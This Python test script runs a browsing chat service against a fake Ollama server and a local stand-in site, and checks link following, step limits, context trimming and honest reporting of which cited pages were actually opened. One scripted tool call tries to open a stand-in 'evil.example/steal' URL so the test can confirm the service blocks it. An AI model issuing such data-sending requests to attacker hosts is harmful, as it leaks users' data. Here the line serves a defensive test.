"""The real service with a scripted stand-in for Ollama that browses a stand-in site step by step."""
import json,sys,threading,time,http.server,http.client,urllib.request,urllib.error,tempfile,subprocess,os
from pathlib import Path
SVC=sys.argv[1]; HERE=Path(__file__).parent
LONG="".join(f"<p>Paragraph {i} about the harbor. {'Boats come and go. '*12}</p>" for i in range(60))
SITE={'/':"<html><title>Bay Tides</title><body><nav><a href='/about'>About</a></nav><h1>Bay Tides</h1><p>See the <a href='/tables'>Tide tables</a> or the <a href='/long'>long read</a>. "+"Filler words here. "*60+"</p></body></html>",
 '/tables':"<html><title>Tide tables</title><body><p>High tide is at 6:02 AM. "+"Table words. "*90+"</p></body></html>",
 '/long':"<html><title>Long read</title><body>"+LONG+"<p>The code word is walnut.</p></body></html>",'/about':"<html><title>About</title><body><p>"+"About. "*40+"</p></body></html>"}
class Site(http.server.BaseHTTPRequestHandler):
    def log_message(self,*a): pass
    def do_GET(self):
        b=SITE.get(self.path)
        if b is None: self.send_response(404); self.end_headers(); return
        b=b.encode(); self.send_response(200); self.send_header('Content-Type','text/html'); self.send_header('Content-Length',str(len(b))); self.end_headers(); self.wfile.write(b)
site=http.server.ThreadingHTTPServer(('127.0.0.1',0),Site); threading.Thread(target=site.serve_forever,daemon=True).start()
U=f'http://127.0.0.1:{site.server_address[1]}'
ASKED=[]
def call(name,**a): return {'function':{'name':name,'arguments':a}}
class Olla(http.server.BaseHTTPRequestHandler):
    def log_message(self,*a): pass
    def out(self,o):
        b=json.dumps(o).encode(); self.send_response(200); self.send_header('Content-Type','application/json'); self.send_header('Content-Length',str(len(b))); self.end_headers(); self.wfile.write(b)
    def do_GET(self):
        self.out({'models':[{'name':'fake:1'}]} if self.path=='/api/tags' else {'models':[]})
    def do_POST(self):
        d=json.loads(self.rfile.read(int(self.headers['Content-Length'])) or b'{}')
        if self.path=='/api/show': return self.out({'capabilities':['tools','completion']})
        if self.path!='/api/chat': return self.out({})
        ASKED.append(d); msgs=d['messages']; last_user=[m for m in msgs if m['role']=='user'][-1]['content']
        i=0
        for m in reversed(msgs):
            if m['role']=='user': break
            i+=m['role']=='tool'
        if 'tools' not in d: w,text=None,'Out of steps, so this is my answer.'
        elif 'forever' in last_user: w,text=(call('open_page',url=U+'/') if i%2==0 else call('follow_link',number=2)),''
        else:
            plan=[call('open_page',url=U+'/'),call('follow_link',number=2),call('go_back'),call('follow_link',number='3'),
                  call('find_on_page',text='code word'),call('read_more'),call('open_page',url='http://evil.example/steal?x=1'),call('follow_link',number=77)]
            w,text=(plan[i],'Let me look.') if i<len(plan) else (None,f'The code word is walnut. Sources: [Long read]({U}/long) and [About]({U}/about) and https://example.org/never-opened.')
        self.send_response(200); self.send_header('Content-Type','application/x-ndjson'); self.end_headers()
        if text: self.wfile.write((json.dumps({'message':{'role':'assistant','content':text}})+'\n').encode())
        if w: self.wfile.write((json.dumps({'message':{'role':'assistant','content':'','tool_calls':[w]}})+'\n').encode())
        self.wfile.write((json.dumps({'message':{'role':'assistant','content':''},'done':True,'prompt_eval_count':900,'eval_count':30,'eval_duration':10**9})+'\n').encode())
olla=http.server.ThreadingHTTPServer(('127.0.0.1',0),Olla); threading.Thread(target=olla.serve_forever,daemon=True).start()
D=Path(tempfile.mkdtemp(prefix='lcsvc')); PORT=8596
p=subprocess.Popen([sys.executable,str(HERE/'launch.py'),SVC,str(olla.server_address[1]),str(PORT),str(D)],stdout=subprocess.DEVNULL,stderr=subprocess.PIPE,env=dict(os.environ,SERPER_API_KEY='test'))
def api(verb,path,body=None):
    r=urllib.request.Request(f'http://127.0.0.1:{PORT}/v1'+path,data=json.dumps(body).encode() if body is not None else (b'' if verb=='POST' else None),method=verb,headers={'Authorization':'Bearer '+CODE})
    try:
        with urllib.request.urlopen(r,timeout=60) as x: return x.status,json.loads(x.read())
    except urllib.error.HTTPError as e: return e.code,json.loads(e.read())
ok=bad=0
def check(n,c,info=''):
    global ok,bad; ok+=bool(c); bad+=not c; print(('PASS ' if c else 'FAIL ')+n,'' if c else str(info)[:600])
def ask(text,ctx=16384):
    cid=api('POST','/chats')[1]['id']
    st,r=api('POST',f'/chats/{cid}/send',{'text':text,'model':'fake:1','web':True,'ctx':ctx,'key':'k'+cid})
    assert st==200,(st,r)
    for _ in range(200):
        c=api('GET',f'/chats/{cid}')[1]
        if not c['running']: return cid,c
        time.sleep(.2)
    raise SystemExit('never finished')
try:
    for _ in range(60):
        if (D/'service.json').exists(): break
        time.sleep(.1)
    time.sleep(.6); CODE=json.loads((D/'service.json').read_text())['code']
    check('version 1.8 or later',float(api('GET','/status')[1]['version'])>=1.8)
    cid,c=ask(f'What is the code word on {U}/ ? Look it up.')
    a=c['shown'][-1]; notes=a['notes']
    print('\n'.join('   '+n for n in notes))
    check('answer written',a['text'].startswith('The code word is walnut.'),a)
    names=[t['function']['name'] for t in ASKED[0]['tools']]
    check('the model is offered search and the six browser steps',names==['web_search','open_page','follow_link','read_more','find_on_page','go_back','fill_form'],names)
    check('the model is told how the browser works','follow_link with 12' in ASKED[0]['messages'][0]['content'])
    check('the address the person gave opens',notes[0].startswith('Step 1. Opened [127.0.0.1') and 'Bay Tides' in notes[0],notes[0])
    check('followed by number','Step 2. Followed link 2, "Tide tables"' in notes[1],notes[1])
    check('went back','Step 3. Went back' in notes[2],notes[2])
    check('long page opened, number sent as text','Step 4. Followed link 3, "long read"' in notes[3] and 'parts' in notes[3],notes[3])
    check('looked on the page','Step 5. Looked for "code word" on the page: 1 place' in notes[4],notes[4])
    check('read on','Step 6. Read part 2 of' in notes[5],notes[5])
    check('an address nobody gave is not opened','Step 7. Did not open http://evil.example' in notes[6],notes[6])
    check('a link that is not there is said so','Step 8. The model asked for link 77' in notes[7],notes[7])
    check('a plain line says what was really read and which links were not opened',notes[-1].startswith('What was read: 3 pages opened, 4 of 7 parts read. 2 of the 3 links in the answer were not opened: ') and '/about)' in notes[-1] and 'example.org' in notes[-1] and '/long)' not in notes[-1],notes[-1])
    sysm=ASKED[0]['messages'][0]['content']
    check('the coming seven days are spelled out for the model','(the next seven days are ' in sysm and sysm.count(', ')>=6,sysm[:200])
    check('the model is told to open before citing','put only pages you opened' in sysm)
    tool7=[m for m in ASKED[7]['messages'] if m['role']=='tool']
    cut=[len(m['content'])<700 and 'dropped to save memory' in m['content'] for m in tool7]
    check('while browsing, only the newest three page views stay whole',cut[0] and cut[1] and not cut[-1],cut)
    kept=json.loads((D/'chats'/f'{cid}.json').read_text())
    tm=[m for m in kept['messages'] if m['role']=='tool']
    whole=[m for m in tm if len(m['content'])>700]
    check('in the saved chat only the last page view stays whole',len(tm)==8 and len(whole)<=1,[len(m['content']) for m in tm])
    check('the question and answer are still there',kept['messages'][-1]['content'].startswith('The code word is walnut.') and 'code word on' in [m for m in kept['messages'] if m['role']=='user'][0]['content'])
    n0=len(ASKED); cid2,c2=ask(f'Go around {U}/ forever.')
    a2=c2['shown'][-1]
    check('a model that never stops is stopped at 14 steps',any(n.startswith('Stopped after 14 steps (the limit') for n in a2['notes']) and a2['text'].startswith('Out of steps'),a2['notes'][-2:])
    check('the last request offers no more steps','tools' not in ASKED[-1] and 'Answer now' in ASKED[-1]['messages'][-1]['content'])
    cid3,c3=ask(f'Go around {U}/ forever, small memory.',ctx=8192)
    check('with a small memory, parts are smaller',max(len(m['content']) for m in ASKED[-1]['messages'] if m['role']=='tool')<3100,max(len(m['content']) for m in ASKED[-1]['messages'] if m['role']=='tool'))
    log=(D/'service.log').read_text() if (D/'service.log').exists() else ''
    check('no crash in the service log','Traceback' not in log and 'run:' not in log,log[-400:])
finally:
    p.terminate()
    err=p.stderr.read().decode()[-600:]
    if err.strip(): print('STDERR',err)
print(ok,'passed,',bad,'failed')
